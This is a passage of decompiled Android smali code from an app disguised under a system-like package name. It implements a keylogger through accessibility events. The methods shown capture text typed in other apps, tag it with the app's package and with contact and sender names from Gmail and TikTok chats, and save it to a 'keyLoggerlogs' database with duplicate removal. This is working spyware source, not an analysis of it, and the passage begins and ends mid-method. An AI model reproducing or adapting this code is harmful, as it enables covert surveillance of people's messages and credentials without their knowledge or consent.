    move-result p0

    .line 637
    if-eqz p0, :cond_1b

    .line 638
    .line 639
    sget-boolean p0, Lcom/android/internet/chats/Sts_chats;->gIsInChatUI:Z

    .line 640
    .line 641
    if-eqz p0, :cond_1e

    .line 642
    .line 643
    sget-object p0, Lcom/android/internet/chats/GetChatInfo_Gmail;->strContactName:Ljava/lang/String;

    .line 644
    .line 645
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 646
    .line 647
    .line 648
    move-result p0

    .line 649
    if-nez p0, :cond_1a

    .line 650
    .line 651
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 652
    .line 653
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Gmail;->strContactName:Ljava/lang/String;

    .line 654
    .line 655
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 656
    .line 657
    :cond_1a
    sget-object p0, Lcom/android/internet/chats/GetChatInfo_Gmail;->strSender:Ljava/lang/String;

    .line 658
    .line 659
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 660
    .line 661
    .line 662
    move-result p0

    .line 663
    if-nez p0, :cond_1e

    .line 664
    .line 665
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 666
    .line 667
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_Gmail;->strSender:Ljava/lang/String;

    .line 668
    .line 669
    iput-object p2, p0, Lj1/u;->j:Ljava/lang/String;

    .line 670
    .line 671
    goto :goto_6

    .line 672
    :cond_1b
    sget-object p0, Ll/c;->g:Ljava/lang/String;

    .line 673
    .line 674
    invoke-virtual {p1, p0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    .line 675
    .line 676
    .line 677
    move-result p0

    .line 678
    if-eqz p0, :cond_1d

    .line 679
    .line 680
    sget-boolean p0, Lcom/android/internet/chats/Sts_chats;->gIsInChatUI:Z

    .line 681
    .line 682
    if-eqz p0, :cond_1e

    .line 683
    .line 684
    sget-object p0, Lcom/android/internet/chats/GetChatInfo_TikTok;->strContactName:Ljava/lang/String;

    .line 685
    .line 686
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 687
    .line 688
    .line 689
    move-result p0

    .line 690
    if-eqz p0, :cond_1c

    .line 691
    .line 692
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 693
    .line 694
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 695
    .line 696
    goto :goto_6

    .line 697
    :cond_1c
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 698
    .line 699
    sget-object p2, Lcom/android/internet/chats/GetChatInfo_TikTok;->strContactName:Ljava/lang/String;

    .line 700
    .line 701
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 702
    .line 703
    goto :goto_6

    .line 704
    :cond_1d
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 705
    .line 706
    iput-object v2, p0, Lj1/u;->n:Ljava/lang/String;

    .line 707
    .line 708
    iput-object v2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 709
    .line 710
    iput-object v2, p0, Lj1/u;->j:Ljava/lang/String;

    .line 711
    .line 712
    :cond_1e
    :goto_6
    sget-object p0, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 713
    .line 714
    iget-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 715
    .line 716
    invoke-static {p2, v2}, Lj1/t;->g(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;

    .line 717
    .line 718
    .line 719
    move-result-object p2

    .line 720
    iput-object p2, p0, Lj1/u;->k:Ljava/lang/String;

    .line 721
    .line 722
    sget-object p0, Lcom/android/internet/Acc_InputText;->db:Ln1/c;

    .line 723
    .line 724
    const-string p2, "keyLoggerlogs"

    .line 725
    .line 726
    sget-object v1, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 727
    .line 728
    invoke-virtual {p0, p2, v1}, Ln1/c;->L(Ljava/lang/String;Lj1/u;)J

    .line 729
    .line 730
    .line 731
    move-result-wide v1

    .line 732
    const-string p0, "insert DB"

    .line 733
    .line 734
    invoke-static {p0}, Lcom/android/internet/Acc_InputText;->removeDuplicatesKeyInput(Ljava/lang/String;)V

    .line 735
    .line 736
    .line 737
    invoke-static {}, Lj1/k;->f()Z

    .line 738
    .line 739
    .line 740
    move-result p0

    .line 741
    if-eqz p0, :cond_1f

    .line 742
    .line 743
    new-instance p0, Ljava/lang/StringBuilder;

    .line 744
    .line 745
    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    .line 746
    .line 747
    .line 748
    const-string p2, "insertEventKeyLogger  :"

    .line 749
    .line 750
    invoke-virtual {p0, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 751
    .line 752
    .line 753
    invoke-virtual {p0, v1, v2}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 754
    .line 755
    .line 756
    const-string p2, " -->"

    .line 757
    .line 758
    invoke-virtual {p0, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 759
    .line 760
    .line 761
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 762
    .line 763
    .line 764
    invoke-virtual {p0, v3}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 765
    .line 766
    .line 767
    invoke-virtual {p0, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 768
    .line 769
    .line 770
    const-string p1, "\n"

    .line 771
    .line 772
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 773
    .line 774
    .line 775
    sget-object p1, Lcom/android/internet/Acc_InputText;->slg_key_log:Lj1/u;

    .line 776
    .line 777
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 778
    .line 779
    .line 780
    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 781
    .line 782
    .line 783
    move-result-object p0

    .line 784
    invoke-static {p0}, Lcom/android/internet/Acc_InputText;->debug(Ljava/lang/String;)V

    .line 785
    .line 786
    .line 787
    :cond_1f
    return-void
.end method

.method private static synthetic lambda$onNewText$0()V
    .locals 4

    .line 1
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 2
    .line 3
    .line 4
    move-result-object v0

    .line 5
    sget-object v1, Lcom/android/internet/Acc_InputText;->strPackageName:Ljava/lang/String;

    .line 6
    .line 7
    sget-object v2, Lcom/android/internet/Acc_InputText;->strKeyLoggingString:Ljava/lang/String;

    .line 8
    .line 9
    invoke-static {v0, v1, v2}, Lcom/android/internet/Acc_InputText;->insertEvent(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;)V

    .line 10
    .line 11
    .line 12
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 13
    .line 14
    .line 15
    move-result-object v0

    .line 16
    sget-object v1, Lcom/android/internet/Acc_InputText;->strKeyLoggingString:Ljava/lang/String;

    .line 17
    .line 18
    sget-object v2, Lcom/android/internet/Acc_InputText;->strPackageName:Ljava/lang/String;

    .line 19
    .line 20
    const/4 v3, 0x0

    .line 21
    invoke-static {v0, v1, v2, v3}, Lu/a;->c(Landroid/content/Context;Ljava/lang/String;Ljava/lang/String;Z)Z

    .line 22
    .line 23
    .line 24
    return-void
.end method

.method public static onNewText(Ljava/lang/CharSequence;Landroid/view/accessibility/AccessibilityEvent;Landroid/view/accessibility/AccessibilityNodeInfo;)V
    .locals 2

    .line 1
    if-eqz p1, :cond_9

    .line 2
    .line 3
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 4
    .line 5
    .line 6
    move-result p2

    .line 7
    if-eqz p2, :cond_0

    .line 8
    .line 9
    goto/16 :goto_1

    .line 10
    .line 11
    :cond_0
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityEvent;->getPackageName()Ljava/lang/CharSequence;

    .line 12
    .line 13
    .line 14
    move-result-object p2

    .line 15
    invoke-static {p2}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 16
    .line 17
    .line 18
    move-result-object p2

    .line 19
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 20
    .line 21
    .line 22
    move-result-object v0

    .line 23
    invoke-virtual {v0}, Landroid/content/Context;->getPackageName()Ljava/lang/String;

    .line 24
    .line 25
    .line 26
    move-result-object v0

    .line 27
    invoke-virtual {p2, v0}, Ljava/lang/String;->equalsIgnoreCase(Ljava/lang/String;)Z

    .line 28
    .line 29
    .line 30
    move-result v0

    .line 31
    if-eqz v0, :cond_1

    .line 32
    .line 33
    return-void

    .line 34
    :cond_1
    invoke-static {}, Lj1/k;->f()Z

    .line 35
    .line 36
    .line 37
    move-result v0

    .line 38
    if-eqz v0, :cond_2

    .line 39
    .line 40
    new-instance v0, Ljava/lang/StringBuilder;

    .line 41
    .line 42
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 43
    .line 44
    .line 45
    const-string v1, "Removed:"

    .line 46
    .line 47
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 48
    .line 49
    .line 50
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getRemovedCount()I

    .line 51
    .line 52
    .line 53
    move-result v1

    .line 54
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 55
    .line 56
    .line 57
    const-string v1, " Add:"

    .line 58
    .line 59
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 60
    .line 61
    .line 62
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getAddedCount()I

    .line 63
    .line 64
    .line 65
    move-result v1

    .line 66
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 67
    .line 68
    .line 69
    :cond_2
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getRemovedCount()I

    .line 70
    .line 71
    .line 72
    move-result v0

    .line 73
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getAddedCount()I

    .line 74
    .line 75
    .line 76
    move-result v1

    .line 77
    if-ge v0, v1, :cond_9

    .line 78
    .line 79
    invoke-static {p0}, Ljava/lang/String;->valueOf(Ljava/lang/Object;)Ljava/lang/String;

    .line 80
    .line 81
    .line 82
    move-result-object v0

    .line 83
    sput-object v0, Lcom/android/internet/Acc_InputText;->valueOf2:Ljava/lang/String;

    .line 84
    .line 85
    invoke-static {}, Ljava/lang/System;->currentTimeMillis()J

    .line 86
    .line 87
    .line 88
    invoke-static {}, Lj1/k;->f()Z

    .line 89
    .line 90
    .line 91
    move-result v0

    .line 92
    if-eqz v0, :cond_3

    .line 93
    .line 94
    new-instance v0, Ljava/lang/StringBuilder;

    .line 95
    .line 96
    invoke-direct {v0}, Ljava/lang/StringBuilder;-><init>()V

    .line 97
    .line 98
    .line 99
    const-string v1, "onNewText pkg="

    .line 100
    .line 101
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 102
    .line 103
    .line 104
    invoke-virtual {v0, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 105
    .line 106
    .line 107
    const-string v1, " removed="

    .line 108
    .line 109
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 110
    .line 111
    .line 112
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getRemovedCount()I

    .line 113
    .line 114
    .line 115
    move-result v1

    .line 116
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 117
    .line 118
    .line 119
    const-string v1, " added="

    .line 120
    .line 121
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 122
    .line 123
    .line 124
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getAddedCount()I

    .line 125
    .line 126
    .line 127
    move-result v1

    .line 128
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 129
    .line 130
    .line 131
    const-string v1, " text=["

    .line 132
    .line 133
    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 134
    .line 135
    .line 136
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 137
    .line 138
    .line 139
    const-string p0, "] index ="

    .line 140
    .line 141
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 142
    .line 143
    .line 144
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getFromIndex()I

    .line 145
    .line 146
    .line 147
    move-result p0

    .line 148
    invoke-virtual {v0, p0}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    .line 149
    .line 150
    .line 151
    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 152
    .line 153
    .line 154
    move-result-object p0

    .line 155
    invoke-static {p0}, Lcom/android/internet/Acc_InputText;->debug(Ljava/lang/String;)V

    .line 156
    .line 157
    .line 158
    :cond_3
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getRemovedCount()I

    .line 159
    .line 160
    .line 161
    move-result p0

    .line 162
    const-string v0, "new empty input2"

    .line 163
    .line 164
    if-nez p0, :cond_4

    .line 165
    .line 166
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getFromIndex()I

    .line 167
    .line 168
    .line 169
    move-result p0

    .line 170
    if-nez p0, :cond_4

    .line 171
    .line 172
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 173
    .line 174
    .line 175
    move-result-object p0

    .line 176
    sget-object p1, Lcom/android/internet/Acc_InputText;->db:Ln1/c;

    .line 177
    .line 178
    invoke-static {p0, p1, v0}, Lcom/android/internet/Acc_InputText;->save_empty_log_2_db(Landroid/content/Context;Ln1/c;Ljava/lang/String;)V

    .line 179
    .line 180
    .line 181
    goto :goto_0

    .line 182
    :cond_4
    invoke-virtual {p1}, Landroid/view/accessibility/AccessibilityRecord;->getAddedCount()I

    .line 183
    .line 184
    .line 185
    move-result p0

    .line 186
    if-nez p0, :cond_5

    .line 187
    .line 188
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 189
    .line 190
    .line 191
    move-result-object p0

    .line 192
    sget-object p1, Lcom/android/internet/Acc_InputText;->db:Ln1/c;

    .line 193
    .line 194
    invoke-static {p0, p1, v0}, Lcom/android/internet/Acc_InputText;->save_empty_log_2_db(Landroid/content/Context;Ln1/c;Ljava/lang/String;)V

    .line 195
    .line 196
    .line 197
    :cond_5
    :goto_0
    sget-object p0, Lcom/android/internet/Acc_InputText;->valueOf2:Ljava/lang/String;

    .line 198
    .line 199
    sput-object p0, Lcom/android/internet/Acc_InputText;->strKeyLoggingString:Ljava/lang/String;

    .line 200
    .line 201
    sput-object p2, Lcom/android/internet/Acc_InputText;->strPackageName:Ljava/lang/String;

    .line 202
    .line 203
    sget-object p0, Lcom/as/mainapp/logging/MyApplication;->s:Landroid/os/HandlerThread;

    .line 204
    .line 205
    if-nez p0, :cond_6

    .line 206
    .line 207
    new-instance p0, Landroid/os/HandlerThread;

    .line 208
    .line 209
    const-string p1, "InputThread"

    .line 210
    .line 211
    invoke-direct {p0, p1}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V

    .line 212
    .line 213
    .line 214
    sput-object p0, Lcom/as/mainapp/logging/MyApplication;->s:Landroid/os/HandlerThread;

    .line 215
    .line 216
    invoke-virtual {p0}, Ljava/lang/Thread;->start()V

    .line 217
    .line 218
    .line 219
    :cond_6
    sget-object p0, Lcom/android/internet/Acc_InputText;->handler:Landroid/os/Handler;

    .line 220
    .line 221
    if-nez p0, :cond_7

    .line 222
    .line 223
    new-instance p0, Landroid/os/Handler;

    .line 224
    .line 225
    sget-object p1, Lcom/as/mainapp/logging/MyApplication;->s:Landroid/os/HandlerThread;

    .line 226
    .line 227
    invoke-virtual {p1}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    .line 228
    .line 229
    .line 230
    move-result-object p1

    .line 231
    invoke-direct {p0, p1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    .line 232
    .line 233
    .line 234
    sput-object p0, Lcom/android/internet/Acc_InputText;->handler:Landroid/os/Handler;

    .line 235
    .line 236
    :cond_7
    sget-object p0, Lcom/android/internet/Acc_InputText;->handler:Landroid/os/Handler;

    .line 237
    .line 238
    if-eqz p0, :cond_8

    .line 239
    .line 240
    new-instance p1, Lcom/android/internet/a;

    .line 241
    .line 242
    invoke-direct {p1}, Lcom/android/internet/a;-><init>()V

    .line 243
    .line 244
    .line 245
    invoke-virtual {p0, p1}, Landroid/os/Handler;->post(Ljava/lang/Runnable;)Z

    .line 246
    .line 247
    .line 248
    :cond_8
    invoke-static {}, Lj1/k;->f()Z

    .line 249
    .line 250
    .line 251
    move-result p0

    .line 252
    if-eqz p0, :cond_9

    .line 253
    .line 254
    new-instance p0, Ljava/lang/StringBuilder;

    .line 255
    .line 256
    invoke-direct {p0}, Ljava/lang/StringBuilder;-><init>()V

    .line 257
    .line 258
    .line 259
    invoke-virtual {p0, p2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 260
    .line 261
    .line 262
    const-string p1, " | typed-> ["

    .line 263
    .line 264
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 265
    .line 266
    .line 267
    sget-object p1, Lcom/android/internet/Acc_InputText;->valueOf2:Ljava/lang/String;

    .line 268
    .line 269
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 270
    .line 271
    .line 272
    const-string p1, "]_"

    .line 273
    .line 274
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 275
    .line 276
    .line 277
    sget-object p1, Lcom/android/internet/Acc_InputText;->strPackageName:Ljava/lang/String;

    .line 278
    .line 279
    invoke-virtual {p0, p1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 280
    .line 281
    .line 282
    invoke-virtual {p0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    .line 283
    .line 284
    .line 285
    move-result-object p0

    .line 286
    invoke-static {p0}, Lcom/android/internet/Acc_InputText;->debug(Ljava/lang/String;)V

    .line 287
    .line 288
    .line 289
    :cond_9
    :goto_1
    return-void
.end method

.method public static declared-synchronized removeDuplicatesKeyInput(Ljava/lang/String;)V
    .locals 14

    .line 1
    const-class p0, Lcom/android/internet/Acc_InputText;

    .line 2
    .line 3
    monitor-enter p0

    .line 4
    :try_start_0
    new-instance v0, Ln1/c;

    .line 5
    .line 6
    invoke-static {}, Lcom/as/mainapp/logging/MyApplication;->b()Lcom/as/mainapp/logging/MyApplication;

    .line 7
    .line 8
    .line 9
    move-result-object v1

    .line 10
    invoke-direct {v0, v1}, Ln1/c;-><init>(Landroid/content/Context;)V

    .line 11
    .line 12
    .line 13
    const-string v1, "keyLoggerlogs"

    .line 14
    .line 15
    const-string v2, "0"

    .line 16
    .line 17
    const/4 v3, -0x1

    .line 18
    invoke-virtual {v0, v1, v2, v3}, Ln1/c;->y(Ljava/lang/String;Ljava/lang/String;I)Ljava/util/Vector;

    .line 19
    .line 20
    .line 21
    move-result-object v1

    .line 22
    invoke-virtual {v1}, Ljava/util/Vector;->isEmpty()Z

    .line 23
    .line 24
    .line 25
    move-result v2
    :try_end_0
    .catchall {:try_start_0 .. :try_end_0} :catchall_0

    .line 26
    if-eqz v2, :cond_0

    .line 27
    .line 28
    monitor-exit p0

    .line 29
    return-void

    .line 30
    :cond_0
    :try_start_1
    invoke-static {}, Ln1/f;->o0()Ljava/lang/String;

    .line 31
    .line 32
    .line 33
    move-result-object v2

    .line 34
    invoke-virtual {v1}, Ljava/util/Vector;->size()I

    .line 35
    .line 36
    .line 37
    move-result v3
    :try_end_1
    .catchall {:try_start_1 .. :try_end_1} :catchall_0

    .line 38
    const/4 v4, 0x2

    .line 39
    if-ge v3, v4, :cond_1

    .line 40
    .line 41
    monitor-exit p0

    .line 42
    return-void

    .line 43
    :cond_1
    const/4 v3, 0x0

    .line 44
    :try_start_2
    invoke-virtual {v1, v3}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 45
    .line 46
    .line 47
    move-result-object v4

    .line 48
    check-cast v4, Lj1/u;

    .line 49
    .line 50
    const/4 v5, 0x1

    .line 51
    :goto_0
    invoke-virtual {v1}, Ljava/util/Vector;->size()I

    .line 52
    .line 53
    .line 54
    move-result v6

    .line 55
    if-ge v5, v6, :cond_8

    .line 56
    .line 57
    invoke-virtual {v1, v5}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 58
    .line 59
    .line 60
    move-result-object v6

    .line 61
    check-cast v6, Lj1/u;

    .line 62
    .line 63
    invoke-static {v2}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 64
    .line 65
    .line 66
    move-result-wide v7

    .line 67
    iget-object v9, v4, Lj1/u;->d:Ljava/lang/String;

    .line 68
    .line 69
    invoke-static {v9}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 70
    .line 71
    .line 72
    move-result-wide v9

    .line 73
    iget-object v11, v6, Lj1/u;->d:Ljava/lang/String;

    .line 74
    .line 75
    invoke-static {v11}, Ljava/lang/Long;->parseLong(Ljava/lang/String;)J

    .line 76
    .line 77
    .line 78
    move-result-wide v11

    .line 79
    cmp-long v13, v7, v9

    .line 80
    .line 81
    if-gtz v13, :cond_8

    .line 82
    .line 83
    cmp-long v9, v7, v11

    .line 84
    .line 85
    if-lez v9, :cond_2

    .line 86
    .line 87
    goto/16 :goto_2

    .line 88
    .line 89
    :cond_2
    iget-object v7, v4, Lj1/u;->d:Ljava/lang/String;

    .line 90
    .line 91
    invoke-static {v7}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 92
    .line 93
    .line 94
    move-result v7

    .line 95
    if-nez v7, :cond_8

    .line 96
    .line 97
    iget-object v7, v6, Lj1/u;->d:Ljava/lang/String;

    .line 98
    .line 99
    invoke-static {v7}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 100
    .line 101
    .line 102
    move-result v7

    .line 103
    if-eqz v7, :cond_3

    .line 104
    .line 105
    goto :goto_2

    .line 106
    :cond_3
    iget-object v7, v4, Lj1/u;->b:Ljava/lang/String;

    .line 107
    .line 108
    invoke-static {v7}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 109
    .line 110
    .line 111
    move-result v7

    .line 112
    if-nez v7, :cond_8

    .line 113
    .line 114
    iget-object v7, v6, Lj1/u;->b:Ljava/lang/String;

    .line 115
    .line 116
    invoke-static {v7}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 117
    .line 118
    .line 119
    move-result v7

    .line 120
    if-eqz v7, :cond_4

    .line 121
    .line 122
    goto :goto_2

    .line 123
    :cond_4
    iget-object v7, v4, Lj1/u;->b:Ljava/lang/String;

    .line 124
    .line 125
    const-string v8, "\u00a0"

    .line 126
    .line 127
    const-string v9, ""

    .line 128
    .line 129
    invoke-virtual {v7, v8, v9}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    .line 130
    .line 131
    .line 132
    move-result-object v7

    .line 133
    invoke-virtual {v7}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    .line 134
    .line 135
    .line 136
    move-result-object v7

    .line 137
    iget-object v8, v6, Lj1/u;->b:Ljava/lang/String;

    .line 138
    .line 139
    const-string v9, "\u00a0"

    .line 140
    .line 141
    const-string v10, ""

    .line 142
    .line 143
    invoke-virtual {v8, v9, v10}, Ljava/lang/String;->replace(Ljava/lang/CharSequence;Ljava/lang/CharSequence;)Ljava/lang/String;

    .line 144
    .line 145
    .line 146
    move-result-object v8

    .line 147
    invoke-virtual {v8}, Ljava/lang/String;->toLowerCase()Ljava/lang/String;

    .line 148
    .line 149
    .line 150
    move-result-object v8

    .line 151
    invoke-virtual {v7, v8, v3}, Ljava/lang/String;->indexOf(Ljava/lang/String;I)I

    .line 152
    .line 153
    .line 154
    move-result v9

    .line 155
    if-eqz v9, :cond_5

    .line 156
    .line 157
    invoke-virtual {v7, v8}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    .line 158
    .line 159
    .line 160
    move-result v7

    .line 161
    if-eqz v7, :cond_7

    .line 162
    .line 163
    goto :goto_1

    .line 164
    :catchall_0
    move-exception v0

    .line 165
    goto :goto_3

    .line 166
    :cond_5
    :goto_1
    invoke-static {}, Lj1/k;->f()Z

    .line 167
    .line 168
    .line 169
    move-result v7

    .line 170
    if-eqz v7, :cond_6

    .line 171
    .line 172
    new-instance v7, Ljava/lang/StringBuilder;

    .line 173
    .line 174
    invoke-direct {v7}, Ljava/lang/StringBuilder;-><init>()V

    .line 175
    .line 176
    .line 177
    const-string v8, "acc_key4  del_id:["

    .line 178
    .line 179
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 180
    .line 181
    .line 182
    iget-wide v8, v6, Lj1/u;->p:J

    .line 183
    .line 184
    invoke-virtual {v7, v8, v9}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    .line 185
    .line 186
    .line 187
    const-string v8, "] \ndel:"

    .line 188
    .line 189
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 190
    .line 191
    .line 192
    invoke-virtual {v7, v6}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 193
    .line 194
    .line 195
    const-string v8, "\ncmp:"

    .line 196
    .line 197
    invoke-virtual {v7, v8}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    .line 198
    .line 199
    .line 200
    invoke-virtual {v7, v4}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    .line 201
    .line 202
    .line 203
    :cond_6
    const-string v7, "keyLoggerlogs"

    .line 204
    .line 205
    iget-wide v8, v6, Lj1/u;->p:J

    .line 206
    .line 207
    invoke-virtual {v0, v7, v8, v9}, Ln1/c;->m(Ljava/lang/String;J)V
    :try_end_2
    .catchall {:try_start_2 .. :try_end_2} :catchall_0

    .line 208
    .line 209
    .line 210
    :cond_7
    add-int/lit8 v5, v5, 0x1

    .line 211
    .line 212
    goto/16 :goto_0

    .line 213
    .line 214
    :cond_8
    :goto_2
    monitor-exit p0

    .line 215
    return-void

    .line 216
    :goto_3
    monitor-exit p0

    .line 217
    throw v0
.end method

.method public static save_empty_log_2_db(Landroid/content/Context;Ln1/c;Ljava/lang/String;)V
    .locals 3

    .line 1
    const-string p0, "0"

    .line 2
    .line 3
    const/4 p2, -0x1

    .line 4
    const-string v0, "keyLoggerlogs"

    .line 5
    .line 6
    invoke-virtual {p1, v0, p0, p2}, Ln1/c;->y(Ljava/lang/String;Ljava/lang/String;I)Ljava/util/Vector;

    .line 7
    .line 8
    .line 9
    move-result-object p0

    .line 10
    invoke-virtual {p0}, Ljava/util/Vector;->isEmpty()Z

    .line 11
    .line 12
    .line 13
    move-result p2

    .line 14
    if-nez p2, :cond_0

    .line 15
    .line 16
    const/4 p2, 0x0

    .line 17
    invoke-virtual {p0, p2}, Ljava/util/Vector;->get(I)Ljava/lang/Object;

    .line 18
    .line 19
    .line 20
    move-result-object p0

    .line 21
    check-cast p0, Lj1/u;

    .line 22
    .line 23
    iget-object p0, p0, Lj1/u;->b:Ljava/lang/String;

    .line 24
    .line 25
    invoke-static {p0}, Landroid/text/TextUtils;->isEmpty(Ljava/lang/CharSequence;)Z

    .line 26
    .line 27
    .line 28
    move-result p0

    .line 29
    if-eqz p0, :cond_0

    .line 30
    .line 31
    return-void

    .line 32
    :cond_0
    new-instance p0, Lj1/u;

    .line 33
    .line 34
    invoke-direct {p0}, Lj1/u;-><init>()V

    .line 35
    .line 36
    .line 37
    new-instance p2, Ljava/lang/StringBuilder;

    .line 38
    .line 39
